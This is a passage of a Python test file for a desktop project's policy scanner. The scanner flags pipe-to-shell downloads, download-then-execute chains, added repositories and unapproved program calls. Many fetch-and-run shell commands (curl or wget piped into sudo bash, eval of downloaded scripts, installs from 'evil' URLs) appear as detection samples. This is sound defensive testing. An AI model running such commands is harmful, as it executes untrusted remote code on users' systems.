                       # executable by position, the third argument of Popen
                       *(f'subprocess.{call}(argv, -1, "/opt/evil")'
                         for call in ("Popen", "run", "call", "check_call", "check_output")),
                       'subprocess.Popen(argv, -1, "evil")',
                       'from subprocess import Popen as P\nP(argv, -1, "/opt/evil")'):
            self.assertTrue(list(unapproved_programs("lib/x.py", sample)), sample)
        for sample in ('subprocess.run(["/usr/bin/git", "status"])', 'subprocess.run([executable, "x"])',
                       'app.run(["evil"])', 'subprocess.CompletedProcess(["evil"], 0)', 'PATH = "/usr/bin:/bin"',
                       'x = "~/.local/bin/swayshellctl"', 'x = "/usr/lib/systemd/systemd"',
                       'subprocess.Popen(argv, -1, "/usr/bin/git")', 'subprocess.Popen(argv, -1, None)',
                       'app.run(argv, -1, "/opt/evil")'):
            self.assertEqual([], list(unapproved_programs("lib/x.py", sample)), sample)
        self.assertEqual([], list(unapproved_programs(MAINTENANCE, 'x = f"/usr/bin/{binary}"')))

    def test_which_is_only_used_as_approved(self):
        found = {(name, function): sorted(texts) for name, source in python_sources()
                 for function, texts in which_uses(source).items()}
        self.assertEqual({key: sorted(texts) for key, texts in APPROVED_DYNAMIC_WHICH.items()}, found)
        for sample in ('shutil.which("wget2")', 'shutil.which(cmd="evil")', 'shutil.which(tool)',
                       'shutil.which(tool or "git")', 'from shutil import which as w\nw("evil")',
                       'look = shutil.which', 'import shutil as s\ns.which("evil")'):
            self.assertTrue(which_uses(sample), sample)
        for sample in ('shutil.which("git")', 'which("evil")', 'shutil.rmtree("evil")'):
            self.assertEqual({}, which_uses(sample), sample)

    def test_tables_that_hold_programs_are_only_read_as_approved(self):
        holders = {name for _, source in python_sources() for name in module_holders(source)}
        self.assertEqual(set(PROGRAM_HOLDERS), holders, "a new table of programs has to be listed and reviewed")
        found = {(name, function): sorted(texts) for name, source in python_sources()
                 for function, texts in holder_reads(source).items()}
        self.assertEqual({key: sorted(texts) for key, texts in APPROVED_HOLDER_READS.items()}, found)
        for sample in ("subprocess.run([COMPONENTS['npm'][0], 'exec', 'evil'])",
                       "subprocess.run([COMPONENTS['curl'][0], url])", 'maintenance.COMPONENTS["npm"]',
                       "from maintenance import COMPONENTS as C", 'getattr(maintenance, "COMPONENTS")',
                       'globals()["AI_TOOLS"]', 'COMPONENTS.get("npm")', "tool, _, _ = AI_TOOLS[name]",
                       "for entry in COMPONENTS.values():\n    pass", "tables = [CORE_PACKAGES]",
                       'T = {"x": (NPM,)}\nrun(T["x"][0])',
                       'T = dict(npm=NPM)\nsubprocess.run([T["npm"], "exec", "evil"])',
                       'T: dict = dict(x="bash")\nrun(T["x"])',
                       'from builtins import dict as d\nT = d(npm=NPM)\nrun(T["npm"])',
                       '(T := dict(a=NPM))\nrun(T["a"])',
                       'if (T := {"x": "bash"}):\n    run(T["x"])'):
            self.assertTrue(holder_reads(sample), sample)
        for sample in ('"npm" in COMPONENTS', "value not in CORE_PACKAGES", "COMPONENTS = {}",
                       'T = {"x": 1}\nrun(T["x"])', 'T = dict(x=1)\nrun(T["x"])'):
            self.assertEqual({}, holder_reads(sample), sample)
        self.assertEqual({"T"}, module_holders("T = dict(npm=NPM)"))
        self.assertEqual({"T"}, module_holders("(T := dict(a=NPM))"))
        self.assertEqual(set(), module_holders("def f():\n    (T := dict(a=NPM))"))
        source = (ROOT / MAINTENANCE).read_text(encoding="utf-8")
        added = source + "\n\ndef added(url):\n    subprocess.run([COMPONENTS['curl'][0], url])\n"
        self.assertEqual(["COMPONENTS['curl'][0]"], holder_reads(added).get("added"))

    def test_the_known_limits_of_the_whitelists_are_declared(self):
        # Examples, not a closed list: each is stated in AGENTS.md and in the docstring, and really is not seen.
        def bullets(text, header):
            block = text.partition(header + "\n")[2].partition("\n\n")[0]
            return [" ".join(item.split()) for item in re.split(r"(?m)^\s*- ", block) if item.strip()]

        agents = (ROOT / "AGENTS.md").read_text(encoding="utf-8")
        self.assertEqual([stated for stated, _, _ in WHITELIST_LIMITS],
                         bullets(agents, "Casos de las listas blancas que no se detectan (ejemplos, no exhaustivos):"))
        self.assertEqual([documented for _, documented, _ in WHITELIST_LIMITS],
                         bullets(inspect.getdoc(unapproved_programs),
                                 "Known cases not detected (examples, not exhaustive):"))
        with warnings.catch_warnings():
            warnings.simplefilter("ignore", SyntaxWarning)  # `\/` is a JavaScript escape that Python warns about
            for _, _, samples in WHITELIST_LIMITS:
                for sample in samples:
                    self.assertEqual([], list(unapproved_programs("lib/x.py", sample)), sample)
                    self.assertEqual([], list(installer_url_findings("lib/x.py", sample)), sample)
                    self.assertEqual(set(), module_holders(sample), sample)
                    for detector in (which_uses, process_references, holder_reads):
                        self.assertEqual({}, detector(sample), sample)
        # the other statements of limits do not claim to be complete either
        stated = " ".join(agents.split())
        self.assertNotIn("(lista cerrada)", stated)
        self.assertIn("Los límites que se citan en esta sección son ejemplos, no exhaustivos", stated)
        self.assertIn("no ve, por ejemplo, un nombre construido al ejecutar", stated)
        self.assertIn("No ve, por ejemplo, una URL concatenada", stated)
        for docstring, header in (
                (__doc__, "Limits of the whitelists, not seen (examples, not exhaustive):"),
                (process_references.__doc__, "Limits, not seen (examples, not exhaustive; AGENTS.md")):
            self.assertIn(header, " ".join(docstring.split()))

    def test_git_is_called_with_an_absolute_path(self):
        self.assertIsNotNone(GIT, "shutil.which('git') must resolve git")
        self.assertTrue(Path(GIT).is_absolute())

    def test_scanned_files_exist(self):
        names = list(scanned_names())
        for prefix in SCANNED_DIRS:
            self.assertTrue(any(name.startswith(prefix) for name in names), prefix)
        self.assertIn("README.md", names)
        self.assertNotIn("AGENTS.md", names)  # excluded: quotes the forbidden terms
        self.assertNotIn("CHANGELOG.md", names)
        self.assertFalse(any(name.startswith("tests/") for name in names))

    def test_the_python_detector_reads_every_python_file(self):
        # Folders and executables are written again here on purpose: trimming python_sources must fail.
        folders = ("bin/", "lib/", "scripts/", "shell/")
        read = {name for name, _ in python_sources()}
        for folder in folders:
            self.assertTrue(any(name.startswith(folder) for name in read), folder)
        expected = {"bin/swayshellctl", "bin/sway-barctl"}  # no suffix: found only by their shebang
        expected |= {name for name in tracked_files() if name.startswith(folders) and name.endswith(".py")}
        self.assertEqual(set(), expected - read, "AGENTS.md rule 1: Python files the detector does not read")

    def test_every_versioned_text_file_is_scanned_and_code_is_read_as_code(self):
        # Folders, suffixes and exclusions are written again here on purpose, and git is asked again:
        # trimming tracked_files, scanned_names or is_code must fail.
        folders = (".github/", "bin/", "config/", "docs/", "examples/", "i18n/", "lib/", "scripts/", "shell/",
                   "systemd/", "themes/")
        listing = subprocess.run(  # noqa: S603 - absolute binary from shutil.which, constant argv
            [GIT, "-C", str(ROOT), "ls-files", "-z"], capture_output=True, check=True, timeout=60).stdout
        covered = {name for name in listing.decode("utf-8", "replace").split("\0")
                   if (ROOT / name).is_file() and ("/" not in name or name.startswith(folders))}
        texts = {name for name in covered if not name.endswith((".png", ".jpeg"))} - {"AGENTS.md", "CHANGELOG.md"}
        self.assertEqual(set(), texts - set(scanned_names()), "AGENTS.md: files the rules do not check")
        code = {"bin/swayshellctl", "bin/sway-barctl"}
        for suffix in (".py", ".sh", ".qml", ".js"):
            found = {name for name in covered if name.endswith(suffix)}
            self.assertTrue(found, suffix)
            code |= found
        self.assertEqual(set(), {name for name in code if not is_code(name)}, "AGENTS.md: code not read as code")
        self.assertLessEqual(code, texts)

    def test_binary_files_are_not_scanned(self):
        names = set(scanned_names())
        self.assertNotIn("shell/icons/web/geforce-now.png", names)
        self.assertTrue(any(name.endswith(".svg") for name in names))  # SVG is text: still scanned
        for name in tracked_files():
            if name.lower().endswith(BINARY_SUFFIXES):
                self.assertNotIn(name, names, name)

    def test_is_text_file_detects_binaries_by_extension_and_null_bytes(self):
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            cases = {"a.txt": (b"plain text\n", True), "b.png": (b"plain text", False),
                     "c.PNG": (b"plain text", False), "d.dat": (b"\x89PNG\r\n\x1a\n\0\0\0", False),
                     "e.svg": (b"<svg/>", True), "f.py": (b"caf\xe9 latin-1\n", True), "g": (b"", True)}
            for name, (content, expected) in cases.items():
                (base / name).write_bytes(content)
                self.assertEqual(expected, is_text_file(base / name), name)

    def test_no_forbidden_sources(self):
        found = [item for name in scanned_names() for item in findings(name)]
        self.assertEqual([], found, "AGENTS.md rule 1: only Sway and official Fedora repositories")

    def test_detector_catches_each_pattern(self):
        for sample in ("sudo dnf copr enable x/y", "dnf copr list", "SwayFX", "copr.fedorainfracloud.org",
                       "layer_effects panel blur enable", "blur_radius 8"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)

    def test_swayfx_terms_are_found_next_to_punctuation(self):
        for sample in ("SwayFX.", "swayfx-git", "(SwayFX)", "set blur_radius, 8", "`layer_effects`",
                       "dnf copr enable x/y.", "dnf copr enable x/y:"):
            self.assertTrue(list(line_findings("docs/x.md", sample)), sample)

    def test_swayfx_keys_are_word_tokens(self):
        for sample in ("blur", "radius", "effects", "layer", "blur radius", "layer-effects",
                       "panel effects", "blur_radiusless", "PANEL_EFFECTS", "LEGACY_PANEL_EFFECTS"):
            self.assertFalse(list(line_findings("shell/x.py", sample)), sample)

    def test_legacy_panel_effects_strings_only_in_sway_autostart(self):
        # NEGATIVE test: LEGACY_PANEL_EFFECTS exists to delete the old SwayFX lines from already
        # installed configs (LEGACY_PANEL_EFFECTS in scripts/sway-autostart.py); it never emits them. Everywhere else
        # the same strings are findings.
        for sample in ('    b"exec_always --no-startup-id swaymsg -q \'layer_effects swayshell-panel-glass blur enable\'",',
                       '    b" && swaymsg -q \'blur_radius 8\'",'):
            self.assertEqual([], list(line_findings(SWAY_AUTOSTART, sample)), sample)
            self.assertTrue(list(line_findings("config/sway-base.conf", sample)), sample)

    def test_copr_list_and_tab_forms_are_tokenized(self):
        for sample in ('["dnf","copr","enable","evil/repo"]',
                       'enable = [SUDO, "--", DNF5, "-y", "copr", "enable", "evil/repo"]',
                       'sudo dnf5 -y "copr"\t"enable" evil/repo',
                       "dnf config-manager addrepo https://evil/repo",
                       "dnf5 config-manager --addrepo=https://evil/repo"):
            self.assertTrue(list(line_findings(self.MAINTENANCE, sample)), sample)

    def test_mise_exception_requires_exact_tokens(self):
        allowed = ('MISE_COPR = "jdxcode/mise"',
                   'MISE_COPR_REPO = "copr:copr.fedorainfracloud.org:jdxcode:mise"',
                   'enable = [SUDO, "--", DNF5, "-y", "copr", "enable", MISE_COPR]',
                   'enable = [SUDO, "--", DNF5, "-y", "copr", "enable", "jdxcode/mise"]',
                   'return fedora_repositories(DNF5).get(MISE_COPR_REPO, {}).get("enabled") == "1"')
        for sample in allowed:
            self.assertEqual([], list(line_findings(self.MAINTENANCE, sample)), sample)
        denied = ('MISE_COPR = "jdxcode/mise-evil"',
                  'MISE_COPR = "evil/jdxcode/mise"',
                  'MISE_COPR_REPO = "copr:copr.fedorainfracloud.org:jdxcode:mise-evil"',
                  '["dnf","copr","enable","jdxcode/mise-evil"]',
                  '["dnf","copr","enable","evil/jdxcode/mise"]',
                  "sudo dnf copr enable jdxcode/mise-evil")
        for sample in denied:
            self.assertTrue(list(line_findings(self.MAINTENANCE, sample)), sample)

    def test_mise_exception_is_limited_to_maintenance(self):
        for sample in ('MISE_COPR = "jdxcode/mise"', '["dnf","copr","enable","jdxcode/mise"]'):
            self.assertTrue(list(line_findings("lib/swayshell/other.py", sample)), sample)

    def test_mise_constants_still_carry_approved_literals(self):
        text = (ROOT / self.MAINTENANCE).read_text(encoding="utf-8", errors="replace")
        self.assertIn('MISE_COPR = "jdxcode/mise"', text)
        self.assertIn('MISE_COPR_REPO = "copr:copr.fedorainfracloud.org:jdxcode:mise"', text)

    def test_other_copr_in_maintenance_still_fails(self):
        # The list-form line replaces the old trivial `sudo dnf copr enable jdxcode/mise-extra`:
        # only the token-bounded exception decides it (substring blanking used to clear it).
        for sample in ("dnf copr enable other/pkg", 'R = "copr:copr.fedorainfracloud.org:other:pkg"',
                       'R = "copr.fedorainfracloud.org:jdxcode:mise" + "copr.fedorainfracloud.org:x:y"',
                       'enable = [SUDO, "--", DNF5, "-y", "copr", "enable", "jdxcode/mise-evil"]',
                       "swayfx", "curl x | sh"):
            self.assertTrue(list(line_findings(self.MAINTENANCE, sample)), sample)

    def test_pipe_to_shell_positive(self):
        for sample in ("curl x | sh", "curl -sL https://x | sh", "wget -qO- x | sudo bash",
                       "curl x |sh", "curl x|sh", "curl x | zsh -s", "curl x | dash", "curl x | /bin/sh",
                       "curl x | sh;", "curl -fsSL x | sh", "curl x | sudo -E bash", "curl x | env sh",
                       "curl x | ksh", "curl x | fish", "curl x | python3", "curl x | /usr/local/bin/bash",
                       "curl x |& sh", 'curl x | "sh"', "curl x | doas sh", "curl x | busybox sh",
                       'bash <(curl -fsSL https://x)', 'sh < <(curl -fsSL https://x)',
                       'sh -c "$(curl -fsSL https://x)"'):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)

    def test_download_then_execute_positive(self):
        for sample in ("curl -fsSL -o /tmp/i.sh https://x && sh /tmp/i.sh",
                       "wget -O /tmp/i.sh https://x; bash /tmp/i.sh",
                       "curl -fsSL --output /tmp/i.sh https://x && sudo bash /tmp/i.sh",
                       "curl -fsSL https://x -o /tmp/i.sh && sh /tmp/i.sh",
                       "curl -fsSLo /tmp/i.sh https://x || env bash /tmp/i.sh"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)

    def test_download_then_execute_negative(self):
        # A download that is only checked (or run by a name that merely starts with sh) is not a finding.
        for sample in ("curl -fsSL -o /tmp/i.sh https://x && sha256sum /tmp/i.sh",
                       "curl -fsSL -o /tmp/i.sh https://x && shellcheck /tmp/i.sh",
                       "curl -fsSL https://x | sha256sum", "curl -fsSL https://x -o /tmp/i.sh",
                       "wget -qO- https://x && shift"):
            self.assertFalse(list(line_findings("shell/x.py", sample)), sample)

    def test_pipe_to_shell_negative(self):
        # Criterion: rule 1 forbids downloads executed by a shell. Without a download there is no
        # external content being executed: `x | sh;`, bare `x|sh`, `x | sh | y` and
        # 'echo "$cmd" | sh' run local/variable content and are not findings (documented decision).
        for sample in ("sha256sum f | sha256sum", "x | sha256sum -c", "a || shortName", "a || sh",
                       "a | shortName", "a | bashrc", "a | shuf", "a | sh.exe", "sh|dash|ksh) echo x ;;",
                       '        sh|dash|ksh) printf \'%s\\n\' "$HOME/.profile" ;;', "bash|zsh) echo x ;;",
                       "a | bash", "x|sh", "x | sh;", "x | sh | y", 'echo "$cmd" | sh',
                       "bash | sh)", "a | sh)", "case $x in curl | sh) echo x ;;"):
            self.assertFalse(list(line_findings("shell/x.py", sample)), sample)

    def test_pipe_after_line_continuation(self):
        joined = logical_lines("curl -fsSL https://x | \\\n  sh\n")
        self.assertEqual(1, len(joined))
        self.assertTrue(list(line_findings("shell/x.py", joined[0][1])), joined)

    def test_other_system_comparisons_positive(self):
        # AGENTS.md rule 9: naming another system as a design reference is a finding.
        for sample in ("# As in Windows 11: monitors on the left",
                       "// at the bottom-left (like Windows), at the top-left",
                       "ordered as in macOS: Start on the left",
                       "ordenada como en Windows 11: monitores",
                       "ordenados como en macOS, cada uno por separado",
                       "igual que en Windows", "al estilo de macOS", "as in Mac OS X", "similar to Windows",
                       "like macOS", "Windows 11 taskbar", "Windows 10"):
            self.assertTrue(list(line_findings("docs/x.md", sample)), sample)

    def test_windows_program_functions_are_not_comparisons(self):
        # NEGATIVE: legitimate Windows-program support and plain words are not findings.
        for sample in ("Select a Windows program (.exe or .msi)",
                       "Creates a Windows virtual machine with Podman and FreeRDP.",
                       "Needed for the Windows virtual machine.",
                       "For programs that only run on Windows",
                       "Could not install icoutils + bubblewrap for Windows program icons.",
                       "Run the .exe with Wine or Proton",
                       "like windows in the taskbar", "as in windows of the same app",
                       "Windows virtual machine stopped.", "Open the Windows machine",
                       "macosx_helper is not an OS name", "Start, current layout windows and Print"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_download_substituted_into_a_shell_positive(self):
        for sample in ('eval "$(curl -fsSL https://x)"', "eval `curl -fsSL https://x`",
                       "source <(curl -fsSL https://x)", ". <(curl -fsSL https://x)",
                       'source /dev/stdin <<< "$(curl -fsSL https://x)"',
                       'bash <<< "$(curl -fsSL https://x)"', 'sudo bash -c "`curl -fsSL https://x`"'):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)

    def test_download_substituted_into_a_shell_negative(self):
        # A substitution is only a finding when its result is evaluated, sourced or run by a shell.
        for sample in ('echo "$(curl -fsSL https://x)"', 'version=$(curl -fsSL https://x)',
                       'retrieval "$(curl -fsSL https://x)"', "# source: curl -fsSL https://x",
                       'eval "$(ssh-agent -s)"', "source <(ssh-agent -s)", 'bash -c "$(printf x)"'):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_pipe_to_other_interpreters_and_wrapped_shells(self):
        for sample in ("curl x | python", "curl x | python3.11", "curl x | perl", "curl x | ruby", "curl x | node",
                       "curl x | sudo -u root bash", "curl x | sudo -n -u root -E bash",
                       "curl x | sudo --user=root bash", "curl x | env FOO=1 sh", "curl x | sudo -- bash",
                       "curl x | doas -u root sh"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)
        for sample in ("curl x | pythonic", "curl x | nodes", "curl x | perlbrew", "curl x | sudo tee /etc/f",
                       "curl x | sudo -u root tee f", "curl x | sudo -u root", "curl x | env FOO=1 cat"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_download_then_execute_variants(self):
        for sample in ('curl -fsSL -o /tmp/i.sh "https://x/?a=1&b=2" && sh /tmp/i.sh',
                       "curl -fsSL https://x > /tmp/i.sh && sh /tmp/i.sh",
                       "curl -fsSL https://x >> /tmp/i.sh; bash /tmp/i.sh",
                       "curl -O https://x/i.sh && bash i.sh",
                       "curl -fsSL -o i.sh https://x && chmod +x i.sh && ./i.sh",
                       "curl -fsSL -o i.sh https://x && source i.sh", "curl -fsSL -o i.sh https://x && . i.sh",
                       "curl -fsSLo/tmp/i.sh https://x && sudo -u root python3 /tmp/i.sh"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)
        for sample in ("curl -fsSL -o i.sh https://x && chmod +x i.sh",
                       "curl -fsSL https://x > /dev/null && sh -n /tmp/i.sh",
                       "curl -fsSL -o i.sh 'https://x/?a=1&b=2' && sha256sum i.sh",
                       "curl -fsSL -o i.sh https://x || exit 1", "curl -fsSL https://x | tee i.sh"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_repository_and_package_urls_positive(self):
        for sample in ("dnf config-manager --add-repo https://x/y.repo",
                       "sudo dnf config-manager --add-repo=https://x/y.repo",
                       "yum-config-manager --add-repo https://x/y.repo",
                       "dnf5 config-manager addrepo --from-repofile=https://x/y.repo",
                       "sudo dnf install https://x/p.rpm", "dnf -y install ftp://x/p.rpm",
                       'enable = [SUDO, "--", DNF5, "-y", "install", "https://x/p.rpm"]',
                       "rpm -ivh https://x/p.rpm", "rpm -Uvh http://x/p.rpm", "rpm --install https://x/p.rpm",
                       "dnf localinstall https://x/p.rpm"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)

    def test_repository_and_package_urls_negative(self):
        for sample in ("dnf install ./local.rpm", "sudo dnf install curl jq", "dnf list --installed https://x",
                       "dnf config-manager --set-enabled fedora-cisco-openh264", "rpm -qa https://x",
                       "rpm -q curl", "dnf makecache --refresh", "curl https://x/p.rpm"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_flatpak_remotes_only_the_approved_flathub(self):
        approved_line = 'return [FLATPAK, "remote-add", "--user", "--if-not-exists", "flathub",'
        one_line = "flatpak remote-add --user --if-not-exists flathub https://dl.flathub.org/repo/flathub.flatpakrepo"
        for sample in (approved_line, one_line):
            self.assertEqual([], list(line_findings(self.MAINTENANCE, sample)), sample)
        denied = ("flatpak remote-add --if-not-exists evil https://evil/repo.flatpakrepo",
                  "flatpak remote-add --user --if-not-exists flathub https://evil/flathub.flatpakrepo",
                  "flatpak remote-add --system flathub https://dl.flathub.org/repo/flathub.flatpakrepo",
                  "flatpak remote-add --user --if-not-exists flathub-beta https://dl.flathub.org/beta",
                  "flatpak remote-add --user --if-not-exists flathub --gpg-import=https://x/key.gpg",
                  "flatpak remote-modify --url=https://x flathub")
        for sample in denied:
            self.assertTrue(list(line_findings(self.MAINTENANCE, sample)), sample)
        # The exception is limited to maintenance.py.
        for sample in (approved_line, one_line):
            self.assertTrue(list(line_findings("lib/swayshell/other.py", sample)), sample)
        for sample in ("flatpak remote-list", "flatpak install flathub org.x.App", 'flatpak remotes --columns=name'):
            self.assertEqual([], list(line_findings(self.MAINTENANCE, sample)), sample)

    def test_flathub_constants_still_carry_approved_literals(self):
        text = (ROOT / self.MAINTENANCE).read_text(encoding="utf-8", errors="replace")
        self.assertIn('FLATHUB = "https://dl.flathub.org/repo"', text)
        self.assertIn('return [FLATPAK, "remote-add", "--user", "--if-not-exists", "flathub",', text)
        self.assertIn('f"{FLATHUB}/flathub.flatpakrepo"]', text)

    def test_swayfx_variants(self):
        for sample in ("sway-fx", "Sway FX", "sway_fx_git", "SceneFX", "libscenefx", "scenefx",
                       "corner_radius 8", "set corner_radius=6", "`corner_radius`"):
            self.assertTrue(list(line_findings("config/x.conf", sample)), sample)
        for sample in ("cornerRadius: 8", "corner_radius_px", "corner radius", "sway fix", "swayshell fx",
                       "swaymsg", "scene effects", "radius: 8"):
            self.assertEqual([], list(line_findings("config/x.conf", sample)), sample)

    def test_other_system_names_styles_and_phrases(self):
        for sample in ("macOS-style", "macOS-like dock", "windows 11", "Win11", "Win 10", "como Windows",
                       "inspired by Windows", "the Mac dock", "like KDE", "como en GNOME", "Windows-style",
                       "KDE-like panel", "GNOME-inspired menu", "inspirado en macOS", "tipo Windows",
                       "copied from KDE Plasma", "modeled after Hyprland", "like the Mac dock", "Mac-style",
                       "igual que Windows", "como el de macOS", "same menu bar: Mac menu bar"):
            self.assertTrue(list(line_findings("docs/x.md", sample)), sample)

    def test_other_system_look_alikes_are_not_findings(self):
        for sample in ("MAC address", "like a MAC address", "Mac addresses are listed", "KDE_SESSION_VERSION",
                       "like kdenlive", "Kdenlive and GIMP", "gnome-keyring is activated on demand",
                       "like gnome-keyring", "Windows-only program", "Windows virtual machine", "like Macros",
                       "WindowsApps are not scanned", "como una ventana", "inspired by the compositor",
                       "Plasma is a state of matter", "copied from the cache"):
            self.assertEqual([], list(line_findings("docs/x.md", sample)), sample)

    def test_pipe_to_more_wrappers_and_interpreters(self):
        for sample in ("curl x | xargs sh -c 'echo'", "curl x | xargs -I{} bash -c 'echo {}'",
                       "curl x | xargs -n1 sudo sh -c y", "curl x | nice sh", "curl x | nice -n 5 bash",
                       "curl x | exec sh", "curl x | command bash", "curl x | time sh", "curl x | pkexec sh",
                       "curl x | su -c sh", "curl x | runuser -u root -- sh", "curl x | lua", "curl x | php",
                       "curl x | lua5.4 -", "curl x | php8.2 -r", "curl x | csh", "curl x | tcsh", "curl x | pwsh",
                       "wget -qO- x | nohup sh", "curl x | setsid bash"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)
        for sample in ("curl x | xargs echo", "curl x | xargs -n1 wc -l", "curl x | xargs shellcheck",
                       "curl x | command -v sh", "curl x | time", "curl x | nice -n 5 tee f", "curl x | su -c 'echo ok'",
                       "curl x | luaunit", "curl x | phpunit", "curl x | cshell", "x | xargs sh -c y",
                       "curl x | runuser -u root -- tee f"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_download_then_execute_with_implicit_or_remote_names(self):
        for sample in ("curl --remote-name https://x/i.sh && bash i.sh",
                       "curl --remote-name-all https://x/i.sh https://x/j.sh; sh i.sh",
                       "wget https://x/i.sh && sh i.sh", "wget -q https://x/i.sh; bash i.sh",
                       "aria2c https://x/i.sh && sh i.sh", "wget https://x/i.sh && chmod +x i.sh && ./i.sh",
                       "curl -fsSL -o i.sh https://x && nice sh i.sh", "curl -fsSL -o i.sh https://x && time sh i.sh",
                       "wget https://x/i.sh || sudo -u root sh i.sh"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)
        for sample in ("wget --spider https://x && sh check.sh", "git fetch origin && bash run.sh",
                       "wget https://x/i.sh && sha256sum i.sh", "wget https://x/i.sh && shellcheck i.sh",
                       "wget https://x/i.sh && command -v sh", "curl -fsSL https://x && sh run.sh",
                       "wget https://x/i.sh || exit 1", "wget https://x/i.sh"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_downloads_written_into_the_repository_configuration(self):
        for sample in ("curl -fsSL https://x/y.repo | sudo tee /etc/yum.repos.d/y.repo",
                       "curl -o /etc/yum.repos.d/x.repo https://x/x.repo",
                       "wget -P /etc/yum.repos.d https://x/x.repo", "curl -fsSL https://x/x.repo | tee x.repo",
                       "curl https://x/x.repo > /tmp/x.repo", "sudo curl -fsSLo /etc/yum.repos.d/x.repo https://x"):
            self.assertTrue(list(line_findings("scripts/x.sh", sample)), sample)
        for sample in ("curl -fsSL https://x/y.repo", "ls /etc/yum.repos.d", "cat /etc/yum.repos.d/fedora.repo | grep x",
                       "curl -fsSL https://x/data.json -o out.json", "sudo tee /etc/sysctl.d/x.conf"):
            self.assertEqual([], list(line_findings("scripts/x.sh", sample)), sample)

    def test_other_ways_to_enable_repositories_and_keys(self):
        for sample in ("dnf --repofrompath=x,https://x/repo install foo",
                       "dnf5 --repofrompath x,https://x/repo list",
                       "dnf config-manager setopt x.enabled=1", 'dnf config-manager setopt "x.enabled=1"',
                       "dnf --setopt=evil.enabled=true install foo", "dnf5 config-manager setopt evil.enabled=on",
                       "rpm --import https://x/RPM-GPG-KEY", "curl -fsSL https://x/key | sudo rpm --import -",
                       "dnf install rpmfusion-free-release", "sudo dnf install -y epel-release",
                       "dnf install terra-release", "dnf install https://mirrors.rpmfusion.org/free/x.rpm",
                       'enable = [SUDO, "--", DNF5, "-y", "install", "rpmfusion-nonfree-release"]'):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)
        for sample in ("dnf config-manager setopt fedora-cisco-openh264.enabled=1",
                       "dnf config-manager setopt x.enabled=0", "dnf --setopt=install_weak_deps=False install -y git",
                       "rpm --import file:///usr/share/rpm-gpg/RPM-GPG-KEY-fedora", "rpm -q --whatprovides curl",
                       "dnf config-manager setopt updates.enabled=true", "dnf repolist --enabled"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_language_package_managers(self):
        for sample in ("pip install https://x/pkg.tar.gz", "python3 -m pip install git+https://x/y.git",
                       "pipx install https://x/y.whl", "npm install https://x/y.tgz", "npm install -g @x/y",
                       "npm i -g typescript", "npm install --global x", "cargo install ripgrep",
                       "cargo install --git https://x/y", "pnpm add -g x", "uv pip install https://x/y.whl",
                       'subprocess.run([pip, "install", "https://x/y.whl"])', "pip install --upgrade ruff==0.17.7"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)
        for sample in ("npm uninstall -g --ignore-scripts x", "npm install",
                       "pip list", "cargo build", "cargo --version", "| Python 3 y pip | python3, python3-pip |",
                       "Codex usa npm con el prefijo de usuario"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_npm_installs_chosen_by_the_user_are_approved_only_in_maintenance(self):
        approved_line = ('args = [npm, "install", "-g", "--ignore-scripts", "--include=optional", "--prefix",')
        self.assertEqual([], list(line_findings(self.MAINTENANCE, approved_line)))
        self.assertTrue(list(line_findings("lib/swayshell/other.py", approved_line)))
        for sample in ('args = [npm, "install", "-g", "--include=optional", "--prefix",',
                       'args = [npm, "install", "-g", "--ignore-scripts", "evil"]',
                       'args = [npm, "install", "https://x/y.tgz", "-g", "--ignore-scripts", "--prefix",',
                       "cargo install --git x ripgrep --ignore-scripts --prefix"):
            self.assertTrue(list(line_findings(self.MAINTENANCE, sample)), sample)

    def test_npm_approved_lines_are_still_in_maintenance(self):
        text = (ROOT / self.MAINTENANCE).read_text(encoding="utf-8", errors="replace")
        self.assertIn('[npm, "install", "-g", "--ignore-scripts", "--include=optional", "--prefix",', text)

    def test_flatpak_installs_from_a_url_or_a_file(self):
        for sample in ("flatpak install https://dl.flathub.org/repo/appstream/com.valvesoftware.Steam.flatpakref",
                       "flatpak install --from https://x/app.flatpakref", "flatpak install --user --from app.flatpakref",
                       "flatpak install ./app.flatpak", "sudo flatpak install -y https://x/app.flatpakref",
                       '[FLATPAK, "install", "--user", "--from", "https://x/app.flatpakref"]'):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)
        for sample in ("flatpak install flathub org.x.App", "flatpak list", "flatpak remote-list",
                       "`.flatpakref` de [Flathub](https://flathub.org/apps/com.valvesoftware.Steam)"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)

    def test_steam_flatpakref_is_approved_only_with_the_flathub_constant_in_maintenance(self):
        steam = '[FLATPAK, "install", "--user", "--from", f"{FLATHUB}/appstream/{STEAM}.flatpakref"],'
        self.assertEqual([], list(line_findings(self.MAINTENANCE, steam)))
        self.assertTrue(list(line_findings("lib/swayshell/other.py", steam)))
        for sample in ('[FLATPAK, "install", "--user", "--from", "https://evil/x.flatpakref"]',
                       '[FLATPAK, "install", "--user", "--from", "app.flatpakref"]',
                       '[FLATPAK, "install", "--user", "--from", FLATHUB, "https://evil/x.flatpakref"]',
                       "flatpak install --from https://dl.flathub.org/repo/appstream/x.flatpakref"):
            self.assertTrue(list(line_findings(self.MAINTENANCE, sample)), sample)
        text = (ROOT / self.MAINTENANCE).read_text(encoding="utf-8", errors="replace")
        self.assertIn(steam.strip().rstrip(","), text)

    def test_downloads_executed_from_python(self):
        for sample in ('exec(urlopen("https://x").read())', "os.system(urllib.request.urlretrieve(u)[0])",
